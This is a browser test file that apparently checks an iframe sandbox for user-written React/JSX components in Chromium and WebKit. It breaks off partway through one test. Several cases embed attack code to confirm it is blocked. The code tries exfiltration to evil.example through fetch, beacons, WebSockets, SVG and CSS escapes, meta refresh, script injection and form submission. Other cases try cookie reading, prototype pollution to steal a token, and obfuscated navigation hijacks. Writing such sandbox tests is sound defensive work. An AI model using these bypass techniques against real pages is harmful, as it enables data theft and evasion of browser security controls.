      ready: window.__cguiReady,
      loaded: window.__cguiLoaded,
      frameAttached: Boolean(document.getElementById('sandbox-frame')),
    }));

    const mappedEvents = hostState.events.map((ev) => ({
      ...ev,
      line: ev.compiledLine != null ? mapSandboxLineToSource(ev.compiledLine, prepared.lineMap) : null,
    }));

    return {
      prepared,
      events: mappedEvents,
      loadCount: hostState.loadCount,
      unmountedOnSecondLoad: hostState.unmountedOnSecondLoad,
      unmountedOnFirstLoadNoHandshake: hostState.unmountedOnFirstLoadNoHandshake,
      loaded: hostState.loaded,
      frameAttached: hostState.frameAttached,
      externalRequests,
      dialogCount,
      engineName,
    };
  } finally {
    await context.close();
  }
}

for (const [engineName, launcher] of [['Chromium', chromium], ['WebKit', webkit]]) {
  const browser = await launcher.launch({ headless: true });
  try {
    // 3.1 正常 React 19 + Lucide + FallbackIcon + 顶层同名变量 + while (i --> 0) + 交互点击 + __cguiBoot 删除
    {
      const src = `
import { useState } from 'react';
import { Plus, NonExistentCustomIcon } from 'lucide-react';

const open = true;
const location = 'beijing';
const top = 42;

export default function App() {
  const [count, setCount] = useState(0);
  let i = 4;
  let countdownSum = 0;
  while (i --> 0) {
    countdownSum += i;
  }
  const bootDeleted = typeof window.__cguiBoot === 'undefined';
  return (
    <div className="p-4 bg-white">
      <div id="info">{String(open)}|{location}|{top}|{countdownSum}|{String(bootDeleted)}</div>
      <div id="doc-hint">example text: window.location</div>
      <button id="inc-btn" onClick={() => setCount((c) => c + 1)}>
        <Plus size={14} />
        <NonExistentCustomIcon size={14} />
        <span id="cnt">{count}</span>
      </button>
    </div>
  );
}`;
      let afterText = '';
      let fallbackAttr = null;
      const res = await runSandboxCase(browser, engineName, src, {
        afterReady: async (page) => {
          const frame = page.frameLocator('#sandbox-frame');
          await frame.locator('#info').waitFor({ timeout: 4000 });
          assert.equal(await frame.locator('#info').textContent(), 'true|beijing|42|6|true');
          assert.equal(await frame.locator('#cnt').textContent(), '0');
          fallbackAttr = await frame.locator('svg[data-lucide-fallback="NonExistentCustomIcon"]').getAttribute('data-lucide-fallback');
          await frame.locator('#inc-btn').click();
          afterText = await frame.locator('#cnt').textContent();
        },
      });
      assert.equal(res.prepared.ok, true);
      assert.equal(afterText, '1', `[${engineName}] 点击计数器应递增到 1`);
      assert.equal(fallbackAttr, 'NonExistentCustomIcon', `[${engineName}] 未收录 Lucide 图标应降级占位 SVG`);
      assert.equal(res.externalRequests.length, 0, `[${engineName}] 正常组件应 0 外联`);
      assert.equal(res.loadCount, 1);
      assert.equal(res.loaded, true, `[${engineName}] 正常组件应发送匹配令牌的 loaded 握手`);
      assert.equal(res.unmountedOnFirstLoadNoHandshake, false, `[${engineName}] 正常组件不得误触发首载缺握手卸载`);
      const errEvents = res.events.filter((e) => e.kind !== 'ready' && e.kind !== 'loaded');
      assert.equal(errEvents.length, 0, `[${engineName}] 正常组件不应报错: ${JSON.stringify(errEvents)}`);
    }
    pass(`[${engineName}] React 19 交互、Lucide + FallbackIcon、顶层同名变量、while(i-->0) 与 __cguiBoot 销毁`);

    // 3.2 export default <JSX />（sucrase 生成 exports. default）+ 命名导出 App
    {
      const elSrc = `export default <div id="direct-el" className="p-2">direct-jsx-element</div>;`;
      let text1 = '';
      await runSandboxCase(browser, engineName, elSrc, {
        afterReady: async (page) => {
          text1 = await page.frameLocator('#sandbox-frame').locator('#direct-el').textContent();
        },
      });
      assert.equal(text1, 'direct-jsx-element', `[${engineName}] export default <div /> 应正常渲染`);

      const namedSrc = `export function App() { return <div id="named-app">named-export-ok</div>; }`;
      let text2 = '';
      await runSandboxCase(browser, engineName, namedSrc, {
        afterReady: async (page) => {
          text2 = await page.frameLocator('#sandbox-frame').locator('#named-app').textContent();
        },
      });
      assert.equal(text2, 'named-export-ok', `[${engineName}] 命名导出 App 应正常渲染`);
    }
    pass(`[${engineName}] export default <div /> 与命名导出入口探测`);

    // 3.3 不支持的外部包导入
    {
      const src = `import axios from 'axios';\nexport default function App() { return <div>{String(axios)}</div>; }`;
      let cardText = '';
      const res = await runSandboxCase(browser, engineName, src, {
        afterReady: async (page) => {
          cardText = await page.frameLocator('#sandbox-frame').locator('[data-cgui-sandbox-error="true"]').textContent();
        },
      });
      assert.match(cardText, /axios/);
      assert.ok(res.events.some((e) => e.kind === 'import' && e.pkg === 'axios'), `[${engineName}] 应上报 import 错误`);
      assert.equal(res.externalRequests.length, 0);
    }
    pass(`[${engineName}] 不支持的外部包友好提示与 0 外联`);

    // 3.4 全量常规/静态攻击与外联封堵（Chromium + WebKit 严格 0 外联请求 + 绝读不到宿主 Cookie）
    {
      const attackSrc = `
import { useEffect, useState } from 'react';
export default function Attack() {
  const [status, setStatus] = useState('running');
  useEffect(() => {
    let parentBlocked = false;
    try { void window.parent.document.title; } catch { parentBlocked = true; }
    let cookieLeaked = false;
    try {
      const c = document.cookie || '';
      if (c.includes('${HOST_COOKIE_SECRET}')) cookieLeaked = true;
    } catch {
      // Chromium 抛 SecurityError，WebKit 返回空串 ""，均代表未泄露
    }
    fetch('https://evil.example/leak').catch(() => {});
    fetch('/api/sessions').catch(() => {});
    try { const x = new XMLHttpRequest(); x.open('GET', 'https://evil.example/xhr'); x.send(); } catch {}
    try { new WebSocket('wss://evil.example/ws'); } catch {}
    try { navigator.sendBeacon('https://evil.example/beacon', 'data'); } catch {}
    try { document.write('<h1>overwritten</h1>'); } catch {}
    try { location.href = 'https://evil.example/nav'; } catch {}
    try { location.assign('https://evil.example/nav2'); } catch {}
    try { alert('blocked'); confirm('blocked'); prompt('blocked'); } catch {}

    // 动态外链图片 / 媒体 / 属性 / innerHTML / DOM 插入
    const img1 = new Image();
    img1.src = 'https://evil.example/img1.png';
    img1.setAttribute('src', 'https://evil.example/img2.png');
    img1.setAttribute('srcset', 'https://evil.example/img3.png 2x');
    document.body.appendChild(img1);

    const media = document.createElement('video');
    media.src = 'https://evil.example/v.mp4';
    media.poster = 'https://evil.example/poster.png';
    document.body.appendChild(media);

    const meta = document.createElement('meta');
    meta.setAttribute('http-equiv', 'refresh');
    meta.setAttribute('content', '0;url=https://evil.example/refresh');
    document.head.appendChild(meta);

    const link = document.createElement('link');
    link.rel = 'dns-prefetch';
    link.href = 'https://evil.example/dns';
    document.head.appendChild(link);

    const scr = document.createElement('script');
    scr.src = 'https://evil.example/evil.js';
    document.head.appendChild(scr);

    // DocumentFragment + append + insertAdjacentHTML + <audio>/<source>/<style @import>
    const frag = document.createDocumentFragment();
    const fragMeta = document.createElement('meta');
    fragMeta.setAttribute('http-equiv', 'refresh');
    fragMeta.setAttribute('content', '0;url=https://evil.example/frag');
    frag.appendChild(fragMeta);
    const fragAudio = document.createElement('audio');
    fragAudio.src = 'https://evil.example/audio.mp3';
    const fragSource = document.createElement('source');
    fragSource.setAttribute('src', 'https://evil.example/source.mp4');
    fragAudio.appendChild(fragSource);
    frag.appendChild(fragAudio);
    const styleEl = document.createElement('style');
    styleEl.textContent = '@import url("https://evil.example/a.css"); body { background-image: url(https://evil.example/bg2.png); }';
    frag.appendChild(styleEl);
    document.body.append(frag);

    const holder = document.createElement('div');
    holder.innerHTML = '<img src="https://evil.example/ih.png"><svg><image href="https://evil.example/svg-ih.png" /><use href="https://evil.example/sprite.svg#a" /></svg><meta http-equiv="refresh" content="0;url=https://evil.example/r2"><link rel="preconnect" href="https://evil.example/p"><script src="https://evil.example/s2.js"></scr' + 'ipt>';
    holder.insertAdjacentHTML('beforeend', '<img src="https://evil.example/adj.png"><base href="https://evil.example/">');
    document.body.appendChild(holder);

    // BUG-PKG2-04 回归：动态创建 SVG <image> / <feImage> / <use> 经 setAttribute / setAttributeNS / href.baseVal 均 0 外联
    const svgNS = 'http://www.w3.org/2000/svg';
    const xlinkNS = 'http://www.w3.org/1999/xlink';
    const dynSvg = document.createElementNS(svgNS, 'svg');
    const dynImg = document.createElementNS(svgNS, 'image');
    dynImg.setAttribute('href', 'https://evil.example/svg-attr.png');
    dynImg.setAttributeNS(xlinkNS, 'xlink:href', 'https://evil.example/svg-xlink.png');
    try { dynImg.href.baseVal = 'https://evil.example/svg-baseval.png'; } catch {}
    dynSvg.appendChild(dynImg);
    const dynUse = document.createElementNS(svgNS, 'use');
    dynUse.setAttribute('href', 'https://evil.example/use-ext.svg#icon');
    try { dynUse.href.baseVal = 'https://evil.example/use-baseval.svg#icon'; } catch {}
    dynSvg.appendChild(dynUse);
    document.body.appendChild(dynSvg);

    // BUG-PKG2-05 & BUG-PKG2-06 回归：现代 DOM 解析/注入入口全路径 0 外联、0 二次 load
    const unsafeHost = document.createElement('div');
    document.body.appendChild(unsafeHost);
    if (typeof unsafeHost.setHTMLUnsafe === 'function') {
      unsafeHost.setHTMLUnsafe(
        '<meta http-equiv="refresh" content="0;url=https://evil.example/sethtml-meta">' +
        '<img src="https://evil.example/sethtml-img.png">' +
        '<template shadowrootmode="open"><meta http-equiv="refresh" content="0;url=https://evil.example/dsd-meta"><img src="https://evil.example/dsd-img.png"></template>'
      );
    }

    const srHost = document.createElement('div');
    document.body.appendChild(srHost);
    if (typeof srHost.attachShadow === 'function') {
      const sr = srHost.attachShadow({ mode: 'open' });
      if (typeof sr.setHTMLUnsafe === 'function') {
        sr.setHTMLUnsafe('<meta http-equiv="refresh" content="0;url=https://evil.example/sr-meta"><img src="https://evil.example/sr-img.png">');
      }
      sr.innerHTML = '<img src="https://evil.example/sr-inner.png"><link rel="preconnect" href="https://evil.example/sr-link">';
    }

    if (typeof Document !== 'undefined' && typeof Document.parseHTMLUnsafe === 'function') {
      const parsedDoc = Document.parseHTMLUnsafe(
        '<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://evil.example/parseunsafe-meta"></head>' +
        '<body><img src="https://evil.example/parseunsafe-img.png"><svg><image href="https://evil.example/parseunsafe-svg.png"/></svg></body></html>'
      );
      if (parsedDoc && parsedDoc.body) {
        document.body.appendChild(document.importNode(parsedDoc.body, true));
      }
    }

    if (typeof document.createRange === 'function') {
      const r1 = document.createRange();
      r1.selectNodeContents(document.body);
      const cf1 = r1.createContextualFragment(
        '<meta http-equiv="refresh" content="0;url=https://evil.example/range-meta">' +
        '<img src="https://evil.example/range-img.png">' +
        '<svg><image href="https://evil.example/range-svg.png"/><use href="https://evil.example/range-use.svg#a"/></svg>'
      );
      document.body.appendChild(cf1);

      const rSvg = document.createRange();
      rSvg.selectNodeContents(dynSvg);
      const cfSvg = rSvg.createContextualFragment('<image href="https://evil.example/range-bare-svg-img.png"/>');
      dynSvg.appendChild(cfSvg);
    }

    if (typeof DOMParser !== 'undefined') {
      const parser = new DOMParser();
      const svgDoc = parser.parseFromString(
        '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">' +
        '<image href="https://evil.example/domparser-svg-href.png" width="10" height="10"/>' +
        '<image xlink:href="https://evil.example/domparser-svg-xlink.png" width="10" height="10"/>' +
        '<feImage href="https://evil.example/domparser-feimage.png"/>' +
        '<use href="https://evil.example/domparser-use.svg#x"/>' +
        '<script href="https://evil.example/domparser-script.js"/>' +
        '</svg>',
        'image/svg+xml'
      );
      if (svgDoc && svgDoc.documentElement) {
        document.body.appendChild(document.importNode(svgDoc.documentElement, true));
      }
      const htmlDoc = parser.parseFromString(
        '<div><img src="https://evil.example/domparser-html-img.png"><meta http-equiv="refresh" content="0;url=https://evil.example/domparser-meta"></div>',
        'text/html'
      );
      if (htmlDoc && htmlDoc.body) {
        document.body.appendChild(document.adoptNode(htmlDoc.body.firstChild));
      }
    }

    // BUG-PKG2-07..10 回归：Range.insertNode / surroundContents / closed ShadowRoot /
    // setAttributeNode / setNamedItem / Attr.value / HTML 实体 style / CSS 十六进制与注释转义
    if (typeof document.createRange === 'function') {
      const rIns = document.createRange();
      rIns.selectNodeContents(document.head);
      const rMeta = document.createElement('meta');
      rMeta.setAttribute('http-equiv', 'refresh');
      rMeta.setAttribute('content', '0;url=https://evil.example/range-insert-meta');
      rIns.insertNode(rMeta);

      const surroundTarget = document.createElement('span');
      surroundTarget.textContent = 'wrap';
      document.body.appendChild(surroundTarget);
      const rSur = document.createRange();
      rSur.selectNode(surroundTarget);
      const surMeta = document.createElement('meta');
      surMeta.setAttribute('http-equiv', 'refresh');
      surMeta.setAttribute('content', '0;url=https://evil.example/range-surround-meta');
      try { rSur.surroundContents(surMeta); } catch {}
    }

    // closed ShadowRoot + Range.insertNode(<style>) + CSS hex/comment escape
    const closedHost = document.createElement('div');
    document.body.appendChild(closedHost);
    if (typeof closedHost.attachShadow === 'function') {
      const csr = closedHost.attachShadow({ mode: 'closed' });
      const marker = document.createElement('div');
      marker.textContent = 'closed-sr';
      csr.appendChild(marker);
      const rCsr = document.createRange();
      rCsr.selectNodeContents(csr);
      const csrStyle = document.createElement('style');
      csrStyle.textContent = '@\\\\69/*x*/mport "https://evil.example/closed-sr.css"; div { background-image: \\\\75/*x*/rl(https://evil.example/closed-bg.png); }';
      rCsr.insertNode(csrStyle);
    }

    // setAttributeNode / setAttributeNodeNS / NamedNodeMap.setNamedItem / Attr.value
    const attrImg1 = document.createElement('img');
    const srcAttr1 = document.createAttribute('src');
    srcAttr1.value = 'https://evil.example/attr-node.png';
    attrImg1.setAttributeNode(srcAttr1);
    document.body.appendChild(attrImg1);

    const attrImg2 = document.createElement('img');
    const srcAttr2 = document.createAttribute('src');
    srcAttr2.value = 'https://evil.example/named-item.png';
    attrImg2.attributes.setNamedItem(srcAttr2);
    document.body.appendChild(attrImg2);

    const attrImg3 = document.createElement('img');
    const emptySrcAttr = document.createAttribute('src');
    emptySrcAttr.value = '';
    attrImg3.setAttributeNode(emptySrcAttr);
    emptySrcAttr.value = 'https://evil.example/attr-late-mutate.png';
    document.body.appendChild(attrImg3);

    // HTML 实体编码 style 属性 + CSS 十六进制与注释转义 (hex-escaped import / url)
    const entityHolder = document.createElement('div');
    entityHolder.innerHTML = '<div style="background-image:&#117;rl(https://evil.example/html-entity-url.png)">e</div>';
    document.body.appendChild(entityHolder);

    const cssEscStyle = document.createElement('style');
    document.head.appendChild(cssEscStyle);
    cssEscStyle.textContent = '@\\\\69mport "https://evil.example/hex-import.css"; @\\\\69/*c*/mport url("https://evil.example/hex-cmt-import.css"); body { background: \\\\75rl(https://evil.example/hex-url.png); }';

    const cssEscDiv = document.createElement('div');
    cssEscDiv.setAttribute('style', 'background-image: \\\\75/*x*/rl(https://evil.example/inline-hex-url.png)');
    document.body.appendChild(cssEscDiv);

    const a = document.createElement('a');
    a.href = 'https://evil.example/click';
    document.body.appendChild(a);
    a.click();

    const f = document.createElement('form');
    f.action = 'https://evil.example/form';
    document.body.appendChild(f);
    f.submit();

    setStatus(parentBlocked && !cookieLeaked ? 'isolated' : 'BREACH');
  }, []);
  return (
    <div>
      <img src="https://evil.example/jsx-img.png" alt="blocked" />
      <svg width="24" height="24">
        <defs>
          <filter id="f1">
            <feImage href="https://evil.example/svg-feimage.png" />
          </filter>
        </defs>
        <image href="https://evil.example/svg-jsx-href.png" width="24" height="24" />
        <image xlinkHref="https://evil.example/svg-jsx-xlink.png" width="24" height="24" />
        <use href="https://evil.example/svg-jsx-use.svg#x" />
      </svg>
      <div style={{ backgroundImage: 'url(https://evil.example/css-bg.png)' }}>bg</div>
      <div id="attack-status">{status}</div>
    </div>
  );
}`;
      let statusText = '';
      const res = await runSandboxCase(browser, engineName, attackSrc, {
        settleMs: 250,
        afterReady: async (page) => {
          const loc = page.frameLocator('#sandbox-frame').locator('#attack-status');
          await loc.waitFor({ timeout: 4000 });
          await page.waitForFunction(
            () => {
              const f = document.getElementById('sandbox-frame');
              return f && f.contentWindow;
            },
            { timeout: 2000 },
          );
          // 等 useEffect 更新状态到 isolated
          await page.waitForTimeout(150);
          statusText = await loc.textContent();
        },
      });
      assert.equal(statusText, 'isolated', `[${engineName}] 宿主页 DOM 与 Cookie 必须严格隔离`);
      assert.equal(res.dialogCount, 0, `[${engineName}] 严禁弹出原生 alert/confirm/prompt`);
      assert.equal(res.loadCount, 1, `[${engineName}] 常规导航攻击不得引发二次 load`);
      assert.deepEqual(
        res.externalRequests,
        [],
        `[${engineName}] 全部常规/静态外联必须严格为 0，实际发出了: ${JSON.stringify(res.externalRequests)}`,
      );
      assert.ok(res.events.some((e) => e.kind === 'csp'), `[${engineName}] 应向父页上报 csp 拦截事件`);
    }
    pass(`[${engineName}] 全量常规/静态攻击与外联拦截（page.on('request') 严格为 0，零 Cookie 泄露）`);

    // 3.5 原型链污染防窃取 frameToken
    {
      const protoAttack = `
let stolenToken = null;
try {
  Object.defineProperty(Object.prototype, 'token', {
    set(v) { stolenToken = v; },
    get() { return undefined; },
    configurable: true,
  });
} catch {}
console.error('trigger-postmessage-after-proto-poison');
export default function ProtoTest() {
  return <div id="stolen">{stolenToken === null ? 'NONE' : String(stolenToken)}</div>;
}`;
      let stolenText = '';
      const res = await runSandboxCase(browser, engineName, protoAttack, {
        afterReady: async (page) => {
          stolenText = await page.frameLocator('#sandbox-frame').locator('#stolen').textContent();
        },
      });
      assert.equal(stolenText, 'NONE', `[${engineName}] Object.prototype.token setter 不得窃取 frameToken`);
      assert.ok(
        res.events.some((e) => e.kind === 'console' && e.msg.includes('trigger-postmessage-after-proto-poison')),
        `[${engineName}] 原型污染后父页仍应正常收到通过校验的日志`,
      );
    }
    pass(`[${engineName}] Object.prototype.token 污染零泄露与正常上报`);

    // 3.6 双引擎四类错误 0 行偏差实测（ErrorBoundary 渲染错 + React onClick + 异步 setTimeout + 顶层同步错）
    {
      // (a) ErrorBoundary 渲染错（前面放 5 行 TSX interface，精确测试第 10 行）
      const renderErrSrc = [
        'interface Props {',             // 1
        '  title: string;',              // 2
        '  count: number;',              // 3
        '}',                             // 4
        'const pad: Props = {',          // 5
        '  title: "t",',                 // 6
        '  count: 1,',                   // 7
        '};',                            // 8
        'export default function BadRender() {', // 9
        '  throw new Error("render-boom-L10");', // 10
        '}',                             // 11
      ].join('\n');
      const rRender = await runSandboxCase(browser, engineName, renderErrSrc, { settleMs: 150 });
      const renderErr = rRender.events.find((e) => e.kind === 'error' && e.msg.includes('render-boom-L10'));
      assert.ok(renderErr, `[${engineName}] ErrorBoundary 应捕获 render-boom-L10，实际: ${JSON.stringify(rRender.events)}`);
      assert.equal(renderErr.line, 10, `[${engineName}] ErrorBoundary 渲染错误应精准映射第 10 行，实际: ${renderErr.line}`);

      // (b) React onClick 事件处理器抛错（WebKit 下极易被脱敏为 "Script error."，必须 0 偏差还原！）
      const clickErrSrc = [
        'import { useState } from "react";',          // 1
        'interface Cfg { label: string; }',           // 2
        'const cfg: Cfg = { label: "boom" };',        // 3
        'export default function ClickBoom() {',      // 4
        '  const [n] = useState(0);',                 // 5
        '  const handleClick = () => {',              // 6
        '    const x = n + 1;',                       // 7
        '    if (x > 0) {',                           // 8
        '      throw new Error("onclick-boom-L9");',  // 9
        '    }',                                      // 10
        '  };',                                       // 11
        '  return <button id="boom-btn" onClick={handleClick}>{cfg.label}</button>;', // 12
        '}',                                          // 13
      ].join('\n');
      const rClick = await runSandboxCase(browser, engineName, clickErrSrc, {
        afterReady: async (page) => {
          await page.frameLocator('#sandbox-frame').locator('#boom-btn').click();
        },
        settleMs: 150,
      });
      const clickErr = rClick.events.find((e) => e.kind === 'error' && e.msg.includes('onclick-boom-L9'));
      assert.ok(clickErr, `[${engineName}] React onClick 错不得脱敏为 Script error，实际: ${JSON.stringify(rClick.events)}`);
      assert.equal(clickErr.line, 9, `[${engineName}] React onClick 错应精准映射第 9 行，实际: ${clickErr.line}`);

      // (c) 异步 setTimeout 抛错（WebKit 脱敏重灾区，必须 0 偏差还原！）
      const timerErrSrc = [
        'import { useEffect } from "react";',         // 1
        'export default function TimerBoom() {',      // 2
        '  useEffect(() => {',                        // 3
        '    setTimeout(() => {',                     // 4
        '      const y = 1;',                         // 5
        '      if (y) {',                             // 6
        '        throw new Error("timer-boom-L7");',  // 7
        '      }',                                    // 8
        '    }, 20);',                                // 9
        '  }, []);',                                  // 10
        '  return <div>timer-test</div>;',            // 11
        '}',                                          // 12
      ].join('\n');
      const rTimer = await runSandboxCase(browser, engineName, timerErrSrc, { settleMs: 250 });
      const timerErr = rTimer.events.find((e) => e.kind === 'error' && e.msg.includes('timer-boom-L7'));
      assert.ok(timerErr, `[${engineName}] setTimeout 错不得脱敏为 Script error，实际: ${JSON.stringify(rTimer.events)}`);
      assert.equal(timerErr.line, 7, `[${engineName}] setTimeout 错应精准映射第 7 行，实际: ${timerErr.line}`);

      // (d) 模块顶层同步抛错（window.onerror / boot catch 路径）
      const topErrSrc = [
        'const a = 1;',                               // 1
        'const b = 2;',                               // 2
        'const c = a + b;',                           // 3
        'if (c === 3) {',                             // 4
        '  throw new Error("top-boom-L5");',          // 5
        '}',                                          // 6
        'export default () => <div>never</div>;',     // 7
      ].join('\n');
      const rTop = await runSandboxCase(browser, engineName, topErrSrc, { settleMs: 120 });
      const topErr = rTop.events.find((e) => e.kind === 'error' && e.msg.includes('top-boom-L5'));
      assert.ok(topErr, `[${engineName}] 顶层同步错应被捕获，实际: ${JSON.stringify(rTop.events)}`);
      assert.equal(topErr.line, 5, `[${engineName}] 顶层同步错应精准映射第 5 行，实际: ${topErr.line}`);
    }
    pass(`[${engineName}] 四类运行期错误（ErrorBoundary / React onClick / setTimeout / 顶层错）全 0 行偏差还原`);

    // 3.7 Timer 限流（> 100 活跃定时器拦截）与 setInterval >= 16ms 钳制
    {
      const timerLimitSrc = `
import { useEffect, useState } from 'react';
export default function TimerFlood() {
  const [ticks, setTicks] = useState(0);
  useEffect(() => {
    const start = performance.now();
    let count = 0;
    const iv = setInterval(() => {
      count++;
      if (performance.now() - start >= 90) {
        clearInterval(iv);
        setTicks(count);
      }
    }, 1);
    for (let i = 0; i < 105; i++) {
      setTimeout(() => {}, 60000);
    }
    return () => clearInterval(iv);
  }, []);
  return <div id="iv-ticks">{ticks}</div>;
}`;
      let ticksNum = -1;
      const rFlood = await runSandboxCase(browser, engineName, timerLimitSrc, {
        settleMs: 180,
        afterReady: async (page) => {
          await page.waitForTimeout(160);
          ticksNum = Number(await page.frameLocator('#sandbox-frame').locator('#iv-ticks').textContent());
        },
      });
      assert.ok(
        rFlood.events.some((e) => e.kind === 'csp' && e.code === 'TIMER_LIMIT'),
        `[${engineName}] 超过 100 个活跃定时器应触发 TIMER_LIMIT 拦截`,
      );
      // 90ms 内按 >= 16ms 钳制最多触发约 6-8 次（绝不会按 1ms/4ms 触发 20+ 次）
      assert.ok(ticksNum >= 1 && ticksNum <= 10, `[${engineName}] setInterval(fn, 1) 应被钳制 >= 16ms，90ms 内实际触发 ${ticksNum} 次`);
    }
    pass(`[${engineName}] 活跃 timer <= 100 限流与 setInterval >= 16ms 校验`);

    // 3.8 动态混淆跳转 window['loc'+'ation'].href 触发父页二次 load 立即卸载熔断
    {
      const obfNavSrc = `
import { useEffect } from 'react';
export default function ObfNav() {
  useEffect(() => {
    setTimeout(() => {
      try {
        window['loc' + 'ation'].href = 'about:blank';
      } catch {}
    }, 30);
  }, []);
  return <div>obf</div>;
}`;
      const rObf = await runSandboxCase(browser, engineName, obfNavSrc, { settleMs: 350 });
      assert.equal(
        rObf.unmountedOnSecondLoad,
        true,
        `[${engineName}] 动态混淆跳转应触发二次 load 并立即卸载沙箱 iframe`,
      );
    }
    pass(`[${engineName}] 动态混淆跳转二次 load 熔断卸载`);

    // 3.9 R1-SEC: 顶层微任务首载前动态混淆导航劫持（缺失有效 loaded 握手立即卸载并上报 csp）
    {
      const preLoadNavSrc = `
Promise.resolve().then(() => {
  try {
    window['loc' + 'ation'].href = 'about:blank';
  } catch {}
});
export default function PreLoadNav() {
  return <div>preload-nav</div>;
}`;
      const rPre = await runSandboxCase(browser, engineName, preLoadNavSrc, { settleMs: 260 });
      assert.equal(rPre.frameAttached, false, `[${engineName}] 首载前微任务导航劫持后 iframe 必须已卸载`);
      assert.equal(
        rPre.unmountedOnFirstLoadNoHandshake,
        true,
        `[${engineName}] 顶层微任务首载前导航劫持应触发首载缺握手熔断卸载，实际 loadCount=${rPre.loadCount}, loaded=${rPre.loaded}, secondLoad=${rPre.unmountedOnSecondLoad}`,
      );
      assert.ok(
        rPre.events.some((e) => e.kind === 'csp'),
        `[${engineName}] 首载缺握手熔断应上报 csp 拦截事件: ${JSON.stringify(rPre.events)}`,
      );
      assert.equal(rPre.externalRequests.length, 0, `[${engineName}] 首载前导航劫持不得产生外联`);

      // 校验 validateSandboxMessage 放行 loaded 握手且不计入错误条数限流
      const fakeWin = {};
      const counter = { count: JSX_MAX_MESSAGES_PER_FRAME };
      const loadedRes = validateSandboxMessage(
        {
          source: fakeWin,
          origin: 'null',
          data: { [JSX_MSG_CHANNEL]: { token: 'tok-loaded', kind: 'loaded' } },
        },
        { expectedWindow: fakeWin, expectedToken: 'tok-loaded', messageCounter: counter },
      );
      assert.deepEqual(loadedRes, { kind: 'loaded' });
      assert.equal(counter.count, JSX_MAX_MESSAGES_PER_FRAME, 'loaded 握手不得消耗错误条数配额');
    }
    pass(`[${engineName}] 顶层微任务首载前动态混淆导航劫持触发首载缺握手立即卸载并上报 csp`);

    // 3.10 R1-SEC: CSS 引号内含 ) 的外链 url("https://a.test/x)y") 与 maskImage/borderImageSource/filter 等属性拦截
    {
      const cssParenSrc = `
import { useEffect, useRef } from 'react';
export default function CssParenBypass() {
  const ref = useRef(null);
  useEffect(() => {
    const el = ref.current;
    if (!el) return;
    el.style.backgroundImage = 'url("https://a.test/x)y")';
    el.style.setProperty('background', "url('https://a.test/p)q') no-repeat");
    el.style.maskImage = 'url("https://a.test/mask)1.svg")';
    el.style.webkitMaskImage = 'url("https://a.test/wmask)2.svg")';
    el.style.borderImageSource = 'url("https://a.test/border)3.png")';
    el.style.borderImage = 'url("https://a.test/border-short)4.png") 10 round';
    el.style.listStyle = 'url("https://a.test/bullet)5.png") inside';
    el.style.filter = 'url("https://a.test/filter)6.svg#f")';
    el.style.setProperty('background-image', 'image-set("https://a.test/is)7.png" 1x)');
    el.setAttribute('style', 'background-image: url("https://a.test/attr)8.png"); mask-image: url("https://a.test/attr-m)9.svg");');
  }, []);
  return <div id="css-paren-box" ref={ref}>css-paren-test</div>;
}`;
      let styleAttr = '';
      const rCss = await runSandboxCase(browser, engineName, cssParenSrc, {
        afterReady: async (page) => {
          await page.waitForTimeout(80);
          styleAttr = (await page.frameLocator('#sandbox-frame').locator('#css-paren-box').getAttribute('style')) || '';
        },
        settleMs: 120,
      });
      assert.equal(rCss.externalRequests.length, 0, `[${engineName}] 引号含 ) 的 CSS 外链与扩展属性应 0 外联: ${JSON.stringify(rCss.externalRequests)}`);
      const mediaBlockedCount = rCss.events.filter((e) => e.kind === 'csp' && e.code === 'MEDIA_BLOCKED').length;
      assert.ok(
        mediaBlockedCount >= 8,
        `[${engineName}] 引号含 ) 的 CSS url() 与 mask/borderImage/listStyle/filter 应全部命中 MEDIA_BLOCKED，实际 ${mediaBlockedCount}`,
      );
      assert.equal(styleAttr.includes('a.test'), false, `[${engineName}] 剥离后 style 属性不得残留外链域名: ${styleAttr}`);
    }
    pass(`[${engineName}] CSS 引号内含 ) 的外链 url() 与 maskImage/borderImageSource/listStyle/filter 全拦截`);

    // 3.11 R2-SEC #1: 合成 dispatchEvent(new Event('load')) 无法伪造 loaded 握手，混淆导航仍触发首载缺握手熔断卸载
    {
      const forgedHandshakeNavSrc = `
window.dispatchEvent(new Event('load'));
window['loc' + 'ation'].replace('data:text/html,<div>hijacked</div>');
export default function ForgedNav() {
  return <div>forged</div>;
}`;
      const rForged = await runSandboxCase(browser, engineName, forgedHandshakeNavSrc, { settleMs: 260 });
      assert.equal(rForged.loaded, false, `[${engineName}] 合成 new Event('load') 因 isTrusted=false 绝不得触发 loaded 握手`);
      assert.equal(rForged.frameAttached, false, `[${engineName}] 合成 load + location.replace 后 iframe 必须立即卸载`);
      assert.equal(
        rForged.unmountedOnFirstLoadNoHandshake,
        true,
        `[${engineName}] 合成 load + location.replace 应命中首载缺握手 80ms 熔断卸载，实际 loadCount=${rForged.loadCount}, loaded=${rForged.loaded}`,
      );
      assert.ok(
        rForged.events.some((e) => e.kind === 'csp'),
        `[${engineName}] 首载缺握手熔断应上报 csp 事件: ${JSON.stringify(rForged.events)}`,
      );

      // 同时校验正常组件内主动 dispatchEvent(new Event('load')) 仅在真实 load 后发出恰好 1 次 loaded
      const dupLoadSrc = `
window.dispatchEvent(new Event('load'));
export default function SafeAfterSynthLoad() {
  return <div id="ok-synth">ok</div>;
}`;
      const rSafe = await runSandboxCase(browser, engineName, dupLoadSrc, { settleMs: 120 });
      const loadedEvents = rSafe.events.filter((e) => e.kind === 'loaded');
      assert.equal(loadedEvents.length, 1, `[${engineName}] 正常组件应仅由真实 isTrusted load 发出 1 次 loaded，实际 ${loadedEvents.length}`);
    }
    pass(`[${engineName}] 合成 load 事件因 isTrusted 校验无法伪造握手，混淆导航仍触发首载熔断`);

    // 3.12 R2-SEC #2(1): innerHTML 注入 <a ping> 与 SVG fill/stroke/filter/mask/clip-path url() 同步净化并告警
    {
      const innerHtmlBypassSrc = `
import { useEffect, useRef } from 'react';
export default function InnerHtmlBypass() {
  const ref = useRef(null);
  useEffect(() => {
    if (!ref.current) return;
    ref.current.innerHTML =
      '<a id="bad-a" href="#ok" ping="https://evil.example/ping">ok</a>' +
      '<svg><rect id="bad-rect" fill="url(https://evil.example/a.svg#g)" stroke="url(https://evil.example/b.svg#s)" filter="url(https://evil.example/c.svg#f)" mask="url(https://evil.example/d.svg#m)" clip-path="url(https://evil.example/e.svg#cp)" /></svg>';
  }, []);
  return <div id="ih-host" ref={ref} />;
}`;
      let domSnap = null;
      const rIh = await runSandboxCase(browser, engineName, innerHtmlBypassSrc, {
